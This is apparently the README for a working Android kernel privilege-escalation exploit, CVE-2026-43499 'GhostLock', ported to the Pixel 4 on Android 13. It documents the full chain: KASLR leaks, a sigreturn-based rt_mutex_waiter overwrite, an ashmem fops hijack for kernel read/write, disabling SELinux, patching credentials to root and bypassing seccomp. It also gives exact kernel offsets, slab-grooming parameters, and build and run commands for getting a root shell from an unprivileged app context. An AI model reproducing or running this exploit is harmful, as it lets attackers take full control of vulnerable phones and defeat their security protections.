# CVE-2026-43499 (GhostLock) port for Google Pixel 4 (flame)

Target: Pixel 4, Android 13 `TP1A.221005.002.B2`,
`4.14.276-g6ef255005cea-ab9062920` (SM8150).

The working exploit is the 4.14 `sigreturn_stack` variant:
- `cve_2026_43499_sigreturn` backend / `sigreturn_stack` middleware.
- KASLR slide from a perf sample of `futex_wake`, using the profile's
  `futex_wake_off` window.
- The stale `rt_mutex_waiter` is overwritten through the `sys_rt_sigreturn`
  fpsimd vregs local buffer on the same thread's kernel stack.
- A holder thread parks a fake `file_operations` table (CFI jump-table entries)
  on a `select()` stack, and the PI race rewrites `ashmem_misc.fops` to it.
- The hijacked ashmem fd becomes an arbitrary kernel read/write channel through
  the overlapping `ashmem_area` name / `configfs_buffer` layout:
  - `read`  -> CFI trampoline for `configfs_read_file`
  - `write` -> CFI trampoline for `configfs_write_bin_file`
- W1 clears `selinux_state.enforcing`, W2 patches the victim child's `cred`
  through the channel, W3 is skipped for shell (no seccomp), and the rooted
  child restores Enforcing via the handoff script.

`src/core/main.cpp` contains the built-in Pixel 4 profile used by `--pixel4`
(the default when no profile argument is supplied). Offsets are relative to
`_text = 0xffffff8008080000`:

- `init_task` 0x2a0d500, `init_cred` 0x2a1e540
- `selinux_state.enforcing` 0x2e333b9
- `ashmem_misc` 0x2b541e8 (`.fops` at +0x10 = 0x2b541f8)
- `ashmem_fops` 0x22b6078
- `futex_wake` 0x1e61bc (size 0x47c)
- `sys_rt_sigreturn` body 0xa9380-0xa9b7c; vregs buffer is `sp+0x10`
- `rt_mutex_waiter` in `futex_wait_requeue_pi` is at `sp_of_sys_rt_sigreturn - 0xa0`
  => `waiter_off = 0xb0` inside the vregs copy
- CFI jump-table slots kept in the holder table:
  0x203ac (`configfs_read_file`), 0x208a0 (`configfs_write_bin_file`),
  0x14ab4/0x14ab8 (ashmem ioctl/compat), 0x14ba8 (ashmem mmap),
  0x21880/0x21884 (ashmem open/release), 0x12bb8 (`noop_llseek`).

## Build

```sh
make -C src lsprivilege        # uses $ANDROID_NDK_HOME or ~/android-ndk-r29
adb push build/native/lsprivilege /data/local/tmp/
adb shell chmod 755 /data/local/tmp/lsprivilege
# Interactive root shell by default (Enforcing restored on exit)
adb shell /data/local/tmp/lsprivilege --pixel4

# Run a custom post-exploitation script as root (passed directly to sh -c)
adb shell /data/local/tmp/lsprivilege --pixel4 --command 'id; /system/bin/setenforce 1'
```

The interactive root shell is the default. The root handoff script is generated
in memory and passed to `/system/bin/sh -c` (no `.lsprivilege_root.sh` file is
created). The script runs `/system/bin/sh -i` over the invoking shell's
stdin/stdout/stderr and restores SELinux Enforcing when the shell exits. The
native parent stays alive until the shell exits (the holder thread's kernel
stack owns the temporary fops table). Pass `--command '<command>'` (or `-c '<command>'`) to run a
custom post-exploitation script as root instead; the argument is passed
verbatim to `/system/bin/sh -c`. Include `/system/bin/setenforce 1` in that
script to restore SELinux Enforcing (the script mode does not add a wrapper or
trap). `--context` also works with `--command` / `-c`: the rooted worker writes the
context directly to `/proc/self/attr/current` before executing the script.

File logging is disabled by default: no `.lsprivilege_ksu.log` is written and
the interactive shell detects completion by polling the SELinux enforcing flag.
Pass `--log-file` to opt into the legacy log file and marker polling.

Expected console lines: `SELinux permissive`,
`child is root with full credentials!`, and for app/seccomp runs
`child seccomp filter bypassed`. With `--log-file`, the log also ends with
`session: done ... enforce=Enforcing`.

## App-context chain (`--no-perf`)

`perf_event_open` is denied by SELinux in the Termux/app context
(`untrusted_app_27`, Seccomp=2), so the app-context chain replaces the perf
probe with a KernelSnitch + `rt_sigreturn` write primitive:

1. A helper child leaks its own `mm_struct` direct-map address with KernelSnitch
   (futex hash collisions; Pixel 4 `mm_struct` slab: 896-byte objects, 36 per
   order-3 slab, SLUB `cpu_partial=13`).
2. It frees a targeted `mm_struct` slab, drains the per-CPU partial list
   (16 spray slabs + 8 prepare slabs), pre-fills the reclaim sockets with 2048
   order-3 SKB messages while the target is still pinned, then closes the leak
   memfd and immediately sends a 256-message capture burst. After the prefill
   (while the target is still pinned) the 4K linear-head and `sk_buff` caches
   are drained to leave 1600 free objects, so the post-free messages cannot
   allocate a new kmalloc-4k order-3 slab for their head and steal the target
   page before their order-3 frag lands in it.
3. The same sigreturn-vregs waiter overwrite (`rt_mutex_adjust_prio_chain`)
   installs fake VMAs into the helper's `mm->mmap`; `/proc/self/maps` then
   exposes `mm->binfmt` (two 32-bit halves) and derives the KASLR slide.
4. The parent uses the same write primitive to install a fake `fops` table on a
   reclaimed page. The existing ashmem/configfs channel then performs W1
   (SELinux), W2 (cred root), and W3 (clear `TIF_SECCOMP` + `seccomp.mode`),
   giving a filter-free root worker in the app context.

App-specific tuning required on this Pixel 4:
- Android 13's phantom-process killer (`max_phantom_processes=32`) counts
  unmanaged child processes per app and can kill Termux `sshd`. Prepare/spray
  allocations pin each `mm_struct` with `/proc/<pid>/mem` (memfd holds
  `mm_count`) in batches of 8 and immediately SIGKILL/spin-reap the children on
  other CPUs. The target slab is filled by a short gated burst (35 pre, leak
  child, 36 post) so no background `mm_struct` allocation can land in it. The
  burst children are SIGKILLed but kept as unreaped zombies at a 1-in-4 stride
  until the capture burst has queued the payload SKBs; this keeps the
  `task_struct`/`sighand` order-3 slab pages (including the target slab's
  order-3 buddy) allocated so the freed target slab cannot coalesce into a
  higher-order block behind the reclaim allocation. The remaining children are
  reaped immediately, and the kept zombies are reaped right after the capture
  burst (well below the phantom-process limit).
- The parked KASLR-leak helper and the inner leak child both kill their
  KernelSnitch collision pthreads (raw per-thread exit via a signal handler)
  and wait for them so the pinned `mm_struct` is the only remaining reference.
  The SIGUSR2 handler is installed and unblocked before collision discovery
  spawns the pthreads, and the raw `clone(SIGCHLD)` child uses raw
  `SYS_getpid` because bionic's cached `getpid()` still names the parent after
  a raw clone (otherwise `tgkill` fails with ESRCH and the threads survive).
  The parked helper then closes every inherited fd except the sockets pinning
  the fake payload page. Once W1 installs the write channel,
  the parent recovers the original VMA head from the still-intact `mm_rb` tree,
  restores `mm->mmap` to it, and kills/reaps the helper. Its normal
  `exit_mmap()` then frees page tables and flushes TLB/ASID state (merely
  NULLing `mm->mmap` would skip that teardown and risk delayed stale-TLB
  corruption), and its pinned SKB pages/sockets are released too.
- The root handoff script uses absolute `/system/bin/setenforce`. With
  `--log-file`, it keeps the log fd open across `setenforce 1` so the
  `session: done enforce=Enforcing` marker can still be appended after SELinux
  becomes enforcing. Without `--log-file`, the script only restores Enforcing
  and writes no log file.

Run from Termux/SSH (app context):

```sh
scp build/native/lsprivilege android-pwn:lsprivilege
ssh android-pwn 'cd ~ && chmod 755 lsprivilege && ./lsprivilege --pixel4 --no-perf'

# Interactive filter-free root shell from app context (default behavior)
ssh -tt android-pwn 'cd ~ && ./lsprivilege --pixel4 --no-perf'

# Custom post-exploitation script from app context
ssh android-pwn 'cd ~ && ./lsprivilege --pixel4 --no-perf --command "id; /system/bin/setenforce 1"'

# Optional: switch the interactive shell to a more privileged SELinux context
# while permissive (e.g. shell or vendor_init; the outer handoff script keeps
# its original context so it can restore Enforcing on exit).
./lsprivilege --pixel4 --no-perf --context u:r:shell:s0
./lsprivilege --pixel4 --no-perf --context u:r:vendor_init:s0
```

By default the exploit writes no files at all: the root handoff script is
passed inline via `/system/bin/sh -c`, and no `.lsprivilege_ksu.log` is written.
Passing `--log-file` enables `$TMPDIR/.lsprivilege_ksu.log`
(`/data/data/com.termux/files/usr/tmp/.lsprivilege_ksu.log`). A successful run
logs `select non-perf slide=...`, `SELinux permissive`,
`child is root with full credentials!`, `child seccomp filter bypassed`, and
(with `--log-file`) `session: done enforce=Enforcing`. In the default
interactive mode, exit the root shell to restore Enforcing; with `--command` / `-c`,
the supplied command is passed directly to `sh -c`.
